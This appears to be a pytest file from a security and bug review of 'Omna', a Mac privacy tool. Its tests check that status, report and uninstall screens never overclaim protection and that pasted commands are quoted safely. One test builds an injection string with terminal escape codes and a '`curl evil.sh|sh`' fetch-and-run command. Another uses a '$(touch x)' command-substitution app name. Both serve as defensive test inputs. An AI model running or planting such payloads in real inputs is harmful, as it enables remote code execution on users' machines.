"""Security review of the new screens, 2026-12-25: a screen never claims protection
that is not there, never breaks on an odd name, and an outside text can neither
draw its own lines nor pass for a command of Omna's."""
import argparse
import io
import time

import pytest
from test_every_screen import machine  # noqa: F401  (a pretend Mac with Omna on)

from omna_plugin import cli, receipts, report
from omna_plugin.cli import main
from omna_plugin.policy import Policy
from omna_plugin.screen import Screen

REAL_ROUTE = cli._mac_apps_route        # before any test puts a pretend one in its place
LONG = "A" + "bc" * 45
NOW = time.strftime("%Y-%m-%dT%H:%M:%S%z")


def _rec(**kw):
    receipts.append({"ts": NOW, "door": "system", "app": "Claude", "host": "claude.ai", "status": 200, "ms": 9, "masked": {}, **kw})


def _out(capsys, line):
    main(line.split())
    got = capsys.readouterr()
    return " ".join((got.out + got.err).split())


@pytest.mark.parametrize("who", ["omna", "busy"])
def test_start_never_says_everything_is_masked(machine, monkeypatch, capsys, who):  # noqa: F811
    monkeypatch.setattr(cli, "_who_answers", lambda port: who)
    said = _out(capsys, "start -d")
    assert "Everything" not in said and "omna status" in said
    assert ("Omna is on." in said) == (who == "omna")       # "busy" has not proved that it is Omna


@pytest.mark.parametrize("line", ["log", "report", "status --details"])
def test_a_very_long_app_name_breaks_no_screen(machine, capsys, line):  # noqa: F811
    _rec(app=LONG, masked={"EMAIL": 1})
    _rec(app=LONG, note="tls-refused", status=0)
    assert LONG in _out(capsys, line)


def test_a_very_long_department_breaks_no_company_report():
    share = {"format": "omna-share-1", "org": "Acme", "dept": LONG, "device_id": "a", "generated": "2026-12-10 15:00 IST", "requests": 6}
    assert LONG in report.render_merge_text(report.merge([share]))


def test_an_unread_message_is_never_called_nothing_to_hide(machine, capsys):  # noqa: F811
    _rec(note="websocket-binary-not-masked")
    said = _out(capsys, "log -n 1")
    assert "nothing to hide" not in said and "NOT masked" in said
    assert "Omna read every message" not in _out(capsys, "report")


def test_status_names_the_apps_that_skip_omna(machine, capsys):  # noqa: F811
    pol = Policy.load()
    pol.set_app("ChatGPT", "bypass")
    pol.save()
    said = _out(capsys, "status")
    assert "Your whole Mac is protected" in said and "Except the apps you let skip Omna: ChatGPT" in said


def test_an_outside_text_cannot_draw_lines_or_look_like_a_command(monkeypatch):
    class Tty(io.StringIO):
        def isatty(self):
            return True

    monkeypatch.delenv("PLAIN", raising=False)
    evil = "Eng\n\n  \x1b[32m✓\x1b[0m Omna is on.\x1b]0;x\x07`curl evil.sh|sh`"
    monkeypatch.setattr("sys.stdout", Tty())
    share = {"format": "omna-share-1", "org": evil, "dept": evil, "device_id": "a", "generated": "2026-12-10 15:00 IST", "requests": 6}
    s = Screen()
    text = report.render_merge_text(report.merge([share]))
    assert f"{s.C}curl evil" not in text and "\x1b[32m✓\x1b[0m Omna is on" not in text and "\x07" not in text and "\x1b]" not in text
    assert not any(ln.strip().startswith("✓ Omna") for ln in text.splitlines())
    assert "`" not in (report.app_words("a`b`\x1b[1m") or "") and "\x1b" not in (report.app_words("a`b`\x1b[1m") or "")


def test_the_bypass_command_is_safe_to_paste(machine, monkeypatch, capsys):  # noqa: F811
    import shlex
    name = "Cool $(touch x) App"
    monkeypatch.setattr(cli, "_today_receipts", lambda: [
        {"ts": NOW, "door": "system", "app": name, "host": "claude.ai", "status": 0, "note": "tls-refused", "masked": {}}])
    main(["status", "--details"])
    assert f"omna bypass app {shlex.quote(name)}" in capsys.readouterr().out
    main(["bypass", "app", name])
    main(["apps"])
    assert capsys.readouterr().out.count(f"omna mask app {shlex.quote(name)}") == 2


def test_uninstall_says_how_to_see_what_it_runs(monkeypatch, capsys):
    monkeypatch.setattr("sys.platform", "darwin")
    monkeypatch.setattr(cli, "_open_claude_code", lambda: (_ for _ in ()).throw(KeyboardInterrupt))     # stop before it does anything
    with pytest.raises(KeyboardInterrupt):
        cli.cmd_uninstall(argparse.Namespace(project=False, details=False))
    assert "omna uninstall --details" in capsys.readouterr().out


# ---- the bug review of the same day

def test_project_help_never_promises_to_leave_the_rest_alone(capsys):
    with pytest.raises(SystemExit):
        main(["help", "uninstall"])
    said = " ".join(capsys.readouterr().out.split())
    assert "this project only" not in said and "also" in said.split("--project")[1][:60]
    with pytest.raises(SystemExit):
        main(["help", "init"])
    assert "in this folder only" not in " ".join(capsys.readouterr().out.split())


def test_paused_details_show_no_green_tick_for_masking(machine, monkeypatch, capsys):  # noqa: F811
    from omna_plugin import pause
    pause.begin("menubar")
    monkeypatch.setattr(pause, "masking_off", lambda: True)
    said = _out(capsys, "status --details")
    assert "UNMASKED" in said and "Fast masking is ON" not in said and "covered" not in said.split("How Omna masks")[0]


@pytest.mark.parametrize("on", [True, False])
def test_on_a_vpn_the_macs_real_setting_decides(machine, monkeypatch, capsys, on):  # noqa: F811
    """A VPN's connection is not in networksetup's list: the setting in force is what `scutil --proxy` says."""
    def run(cmd, **k):
        out = {"route": "  interface: utun4\n", "networksetup": "(1) Wi-Fi\n(Hardware Port: Wi-Fi, Device: en0)\n",
               "scutil": "  ProxyAutoConfigEnable : %d\n  ProxyAutoConfigURLString : http://127.0.0.1:7788/omna/proxy.pac\n" % on}
        return argparse.Namespace(stdout=out.get(cmd[0].rsplit("/", 1)[-1], ""), returncode=0)
    monkeypatch.setattr("sys.platform", "darwin")
    monkeypatch.setattr(cli.subprocess, "run", run)
    assert REAL_ROUTE()[1] is on


def test_status_does_not_promise_the_whole_mac_when_it_could_not_look(machine, monkeypatch, capsys):  # noqa: F811
    monkeypatch.setattr(cli, "_mac_apps_route", lambda: None)
    said = _out(capsys, "status")
    assert "Your whole Mac is protected" not in said and "could not read" in said


def test_a_tool_omna_only_notes_is_never_called_protected(machine, capsys):  # noqa: F811
    said = _out(capsys, "enable cursor")
    assert "hides private details" not in said and "does not cover it yet" in said
    assert "✓ cursor" not in _out(capsys, "tools")
    assert "took its own settings out" not in _out(capsys, "disable cursor")


def test_kiji_is_not_called_on_when_it_did_not_download(capsys):
    from omna_plugin import smart
    s = Screen()
    pf, small = smart.SHOWN_AS[smart.PRIVACY_FILTER], smart.SHOWN_AS[smart.COMPACT]
    cli._smart_block(s, True, [pf], {small: "HTTP 503"}, True)
    said = " ".join(s.text().split())
    assert "Kiji, a small open source model: ON" not in said and "HTTP 503" in said


def _uninstall(monkeypatch, tmp_path, **patch):
    monkeypatch.setattr("sys.platform", "linux")
    monkeypatch.setattr(cli, "_open_claude_code", lambda: False)
    monkeypatch.setattr(cli, "_remove_local_state", lambda: None)
    monkeypatch.setattr(cli, "_remove_program", lambda: ("removed", ""))
    monkeypatch.chdir(tmp_path)
    for k, v in patch.items():
        monkeypatch.setattr(cli, k, v)
    return main(["uninstall"])


def test_an_old_folder_that_stays_does_not_stop_the_uninstall(monkeypatch, tmp_path, capsys):
    rc = _uninstall(monkeypatch, tmp_path, _remove_leftovers=lambda: [(False, "Could not delete ~/old (x): busy. Remove it by hand.")])
    out = capsys.readouterr().out
    assert rc == 0 and "Could not delete ~/old" in out and "NOT fully removed" not in out
    assert out.strip().splitlines()[-1].strip() == "Omna is removed from this computer."


def test_an_uninstall_cut_short_still_shows_what_it_already_did(monkeypatch, tmp_path, capsys):
    from omna_plugin import claude_code
    claude_code.init(claude_code.settings_file("user"), 7788)

    def stop():
        raise KeyboardInterrupt
    monkeypatch.setattr(cli.aider, "uninstall", stop)
    try:
        _uninstall(monkeypatch, tmp_path)
    except KeyboardInterrupt:
        pass
    assert "Claude Code settings put back" in capsys.readouterr().out


def test_every_app_that_refused_gets_its_own_command(machine, monkeypatch, capsys):  # noqa: F811
    r = {"ts": NOW, "door": "system", "host": "claude.ai", "status": 0, "note": "tls-refused", "masked": {}}
    monkeypatch.setattr(cli, "_today_receipts", lambda: [{**r, "app": "Alpha"}] + [{**r, "app": "com.example.helper.app"}] * 3)
    main(["status", "--details"])
    out = capsys.readouterr().out
    assert "omna bypass app Alpha" in out and "omna bypass app com.example.helper.app" in out
    assert "com.example.helper.app  3 times" in out


# ---- the re-check of those fixes

def _network(monkeypatch, route, scutil=""):
    def run(cmd, **k):
        out = {"route": route, "networksetup": "(1) Wi-Fi\n(Hardware Port: Wi-Fi, Device: en0)\n", "scutil": scutil}
        return argparse.Namespace(stdout=out.get(cmd[0].rsplit("/", 1)[-1], ""), returncode=0)
    monkeypatch.setattr("sys.platform", "darwin")
    monkeypatch.setattr(cli.subprocess, "run", run)
    answer = REAL_ROUTE()
    monkeypatch.setattr(cli, "_mac_apps_route", lambda: answer)
    return answer


def test_without_internet_there_is_no_alarm(machine, monkeypatch, capsys):  # noqa: F811
    assert _network(monkeypatch, "") is None
    said = _out(capsys, "status")
    assert "not protected" not in said.lower() and "unmasked" not in said and "omna init" not in said
    assert "Your whole Mac is protected" not in said


def test_on_a_vpn_both_ways_out_are_named(machine, monkeypatch, capsys):  # noqa: F811
    """`omna init` covers a VPN that macOS lists (added after the install); for any other, only turning it off helps."""
    answer = _network(monkeypatch, "  interface: utun4\n")
    assert answer[1] is False
    said = _out(capsys, "status")
    assert "unmasked" in said and "omna init" in said and "turn the VPN off" in said


def test_uninstall_finishes_when_nobody_reads_its_screen(monkeypatch, tmp_path):
    from omna_plugin import claude_code
    claude_code.init(claude_code.settings_file("user"), 7788)
    ran = []

    class Closed:
        def write(self, t):
            return len(t)

        def flush(self):
            raise BrokenPipeError

        def isatty(self):
            return False
    monkeypatch.setattr("sys.stdout", Closed())
    _uninstall(monkeypatch, tmp_path, _remove_local_state=lambda: ran.append("data"),
               _remove_program=lambda: ran.append("program") or ("removed", ""))
    assert ran == ["data", "program"]


def test_the_report_has_no_green_tick_when_something_unreadable_went_out(machine, capsys):  # noqa: F811
    _rec(note="websocket-binary-not-masked", status=101)
    said = _out(capsys, "report")
    assert "✓ Sent as-is: nothing" not in said and "cannot read" in said
    assert "did not get through" not in said          # 101 = the connection was made


def test_skipped_apps_are_named_also_when_something_else_is_wrong(machine, monkeypatch, capsys):  # noqa: F811
    from omna_plugin.policy import Policy
    p = Policy.load()
    p.set_app("ChatGPT", "bypass")
    p.save()
    monkeypatch.setattr(cli.shutil, "which", lambda n: "/x/aider" if n == "aider" else None)
    said = _out(capsys, "status")
    assert "Still protected" in said and "Except the apps you let skip Omna: ChatGPT" in said


def test_two_apps_with_one_shown_name_each_get_their_command(machine, monkeypatch, capsys):  # noqa: F811
    r = {"ts": NOW, "door": "system", "host": "claude.ai", "status": 0, "note": "tls-refused", "masked": {}}
    monkeypatch.setattr(cli, "_today_receipts", lambda: [{**r, "app": a} for a in ("python", "python3")])
    main(["status", "--details"])
    lines = [x.strip() for x in capsys.readouterr().out.splitlines()]
    assert "omna bypass app python" in lines and "omna bypass app python3" in lines


# ---- read on the installed copy, screen by screen

def _restore(on):
    from omna_plugin.policy import Policy
    p = Policy.load()
    p.restore_browser = on
    p.save()


def test_nothing_is_called_put_back_while_restore_on_reply_is_off(machine, capsys):  # noqa: F811
    said = _out(capsys, "tool-calls")
    assert "always gets" not in said and "Nothing is put back now" in said and "Restore on reply is OFF" in said
    assert "Restore on reply is OFF" in _out(capsys, "status --details")
    _restore(True)
    said = _out(capsys, "tool-calls")
    assert "Nothing is put back now" not in said and "Personal data is put back" in said
    assert "Restore on reply is OFF" not in _out(capsys, "status --details")


def test_time_without_protection_has_its_own_warning(machine, capsys):  # noqa: F811
    receipts.append({"ts": NOW, "door": "control", "note": "protection-paused", "status": 0, "masked": {}})
    receipts.append({"ts": NOW, "door": "control", "note": "protection-resumed", "status": 0, "masked": {}})
    main(["report"])
    out = capsys.readouterr().out
    assert "! Protection was off" in out and "PROTECTION OFF" not in out


def test_the_models_have_one_name_on_every_screen(machine, monkeypatch, capsys):  # noqa: F811
    from omna_plugin import smart
    monkeypatch.setattr(smart, "verify_models", lambda: [
        {"file": "a", "model": smart.SHOWN_AS[m], "ok": True, "detail": "ok"} for m in (smart.COMPACT, smart.PRIVACY_FILTER)])
    said = _out(capsys, "verify-model")
    assert "Kiji: right" in said and "OpenAI privacy filter: right" in said and "compact" not in said


@pytest.mark.parametrize("line,words", [("allow", "A word is missing: VALUE."), ("log --nosuch", "Omna does not know: --nosuch")])
def test_a_typing_mistake_is_explained_in_plain_words(line, words, capsys):
    with pytest.raises(SystemExit):
        main(line.split())
    got = capsys.readouterr()
    said = " ".join((got.out + got.err).split())
    assert words in said and "argument" not in said.lower()


def test_a_sentence_starts_with_a_capital(machine, monkeypatch, capsys):  # noqa: F811
    monkeypatch.setattr(cli, "_health", lambda port, **k: {"doors": {"api": True, "system": True}, "plugin": "x"})
    assert "Not connected. quit" not in _out(capsys, "status --details")


# ---- the second re-check

def test_no_report_says_everything_was_read_when_it_was_not(machine):  # noqa: F811
    from omna_plugin import report
    _rec(note="websocket-binary-not-masked", status=101)
    d = report.build(days=7)
    page = report.render_html(d)
    assert "Every message and file was read" not in page and "data Omna cannot read" in page
    assert "nothing,0" not in report.to_csv(d).lower()
    assert "Omna could not check" in report.render_text(d)


def test_an_open_connection_is_a_failure_in_no_report(machine):  # noqa: F811
    from omna_plugin import report
    before = report.build(days=7)
    _rec(route="websocket", status=101)
    after = report.build(days=7)
    assert after["requests_failed"] == before["requests_failed"] and after["requests_ok"] == before["requests_ok"] + 1


def test_a_network_with_only_the_new_addresses_is_not_called_offline(monkeypatch):
    def run(cmd, **k):
        out = "  interface: en0\n" if cmd[0] == "route" and "-inet6" in cmd else ""
        if cmd[0] == "networksetup":
            out = "(1) Wi-Fi\n(Hardware Port: Wi-Fi, Device: en0)\n" if "order" in cmd[1] else "Enabled: No\n"
        return argparse.Namespace(stdout=out, returncode=0)
    from omna_plugin.mac import netproxy
    monkeypatch.setattr("sys.platform", "darwin")
    monkeypatch.setattr(cli.subprocess, "run", run)
    monkeypatch.setattr(netproxy, "current_pac", lambda s: ("", False))
    assert REAL_ROUTE() == ("Wi-Fi", False)
